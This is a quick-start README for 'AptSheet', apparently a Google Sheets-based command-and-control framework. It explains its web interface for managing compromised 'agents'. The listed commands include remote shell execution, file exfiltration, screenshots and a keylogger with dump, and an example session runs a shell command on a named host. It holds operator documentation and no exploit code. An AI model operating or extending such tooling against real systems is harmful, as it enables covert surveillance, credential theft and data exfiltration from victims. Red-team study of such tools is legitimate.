# 🎯 AptSheet Web UI - Quick Start

## What's New

The AptSheet C2 now includes a **completely revamped web interface** with:

✅ **Built-in Terminal CLI** - Same commands as shell CLI, directly in browser  
✅ **Real-time Updates** - WebSocket-based instant feedback  
✅ **Beautiful Modern UI** - Clean, professional interface  
✅ **Dashboard** - Statistics and metrics  
✅ **Task Monitor** - Live task execution tracking  
✅ **File Browser** - Download exfiltrated files  
✅ **Agent Sidebar** - One-click agent selection  

## Installation

```bash
# Install dependencies
pip install flask flask-socketio python-socketio gevent gevent-websocket

# Or install all requirements
pip install -r requirements.txt
```

## Start Web UI

**Quick start:**
```bash
./start_webui.sh
```

**Or via run.sh:**
```bash
./run.sh webui
```

**Or directly:**
```bash
python3 server/web_ui.py
```

## Access

Open your browser:
- **Local**: http://127.0.0.1:5000
- **Network**: http://YOUR_SERVER_IP:5000

## Terminal Commands

The web terminal supports **all CLI commands**:

### Basic Commands
```
agents              # List all agents
use <agent_id>      # Select an agent
back                # Deselect agent
info                # Show agent info
stats               # Server statistics
help                # Show help
clear               # Clear screen
```

### Agent Commands (after `use`)
```
shell <command>     # Execute command
download <path>     # Exfiltrate file
sysinfo             # System info
screenshot          # Capture screen
ls <path>           # List directory
pwd                 # Current directory
keylog_start        # Start keylogger
keylog_stop         # Stop keylogger
keylog_dump         # Dump keystrokes
```

## Example Session

```
aptsheet > agents
  💚 74969f87  srv-oteria  Linux 6.12.90+deb13.1-amd64

aptsheet > use 74969f87
  🎯 Agent selected: srv-oteria

aptsheet (srv-oteria) > shell whoami
  ✅ Task created: task_abc123
  ⏳ Waiting for execution...
  ✅ Task completed!
  
  otadmin

aptsheet (srv-oteria) > sysinfo
  [Shows system information]

aptsheet (srv-oteria) > ls /tmp
  [Shows directory listing]
```

## Features

### 🖥️ Terminal Tab
- Interactive CLI identical to shell
- Command history (↑/↓ arrows)
- Real-time task execution
- Color-coded output

### 📊 Dashboard Tab
- Total agents count
- Active agents
- Total tasks
- API call statistics

### 📋 Tasks Tab
- Recent task history
- Status (pending/completed/failed)
- Agent mapping
- Timestamps

### 📁 Files Tab
- Exfiltrated files list
- File sizes and timestamps
- One-click download

### 🛰️ Sidebar
- Live agent list
- Status indicators
- One-click selection
- Auto-refresh

## Architecture

```
Browser ←WebSocket→ Flask-SocketIO ←→ CLI Server ←→ Database
                                            ↓
                                      Google Sheets
```

**Benefits:**
- **No API overhead** - Uses shared database
- **Real-time** - WebSocket push updates
- **Shared backend** - Same logic as shell CLI
- **Fast** - Database caching

## Running with C2 Server

**Option 1: Standalone (testing)**
```bash
# Just web UI (reads existing database)
./start_webui.sh
```

**Option 2: With C2 Server (production)**
```bash
# Terminal 1: Start C2 server
./run.sh start-server

# Terminal 2: Start web UI
./start_webui.sh
```

Both share the same `c2_state.db` database.

## Troubleshooting

### Dependencies missing
```bash
pip install flask flask-socketio python-socketio gevent gevent-websocket
```

### Port already in use
```bash
# Kill process on port 5000
lsof -ti:5000 | xargs kill -9

# Or change port in server/web_ui.py
```

### Terminal not responding
```bash
# Check database exists
ls -la c2_state.db

# Restart C2 server if running
./run.sh stop-server
./run.sh start-server
```

## Production Deployment

For production, use Gunicorn:

```bash
gunicorn -k geventwebsocket.gunicorn.workers.GeventWebSocketWorker \
         -w 1 \
         -b 127.0.0.1:5000 \
         server.web_ui:app
```

**Security recommendations:**
- Use HTTPS (nginx reverse proxy)
- Restrict to localhost or VPN
- Add authentication layer
- Change SECRET_KEY

## Documentation

Full documentation: [docs/WEB_UI.md](docs/WEB_UI.md)

## Comparison: Shell CLI vs Web UI

| Feature | Shell CLI | Web UI |
|---------|-----------|--------|
| All commands | ✅ | ✅ |
| Real-time | ✅ | ✅ |
| Remote access | SSH only | ✅ Browser |
| Multi-tab | ❌ | ✅ |
| File browser | ❌ | ✅ |
| Dashboard | ❌ | ✅ |
| Mobile friendly | ❌ | ✅ |

**Use shell CLI for:** Server-side operations, scripting, SSH sessions  
**Use web UI for:** Remote access, monitoring, multi-agent management

## Summary

```bash
# 1. Install dependencies
pip install flask flask-socketio python-socketio gevent gevent-websocket

# 2. Start web UI
./start_webui.sh

# 3. Open browser
# http://127.0.0.1:5000

# 4. Use terminal
aptsheet > agents
aptsheet > use <agent_id>
aptsheet (hostname) > shell whoami
```

**That's it!** You now have a full-featured web terminal for your C2.
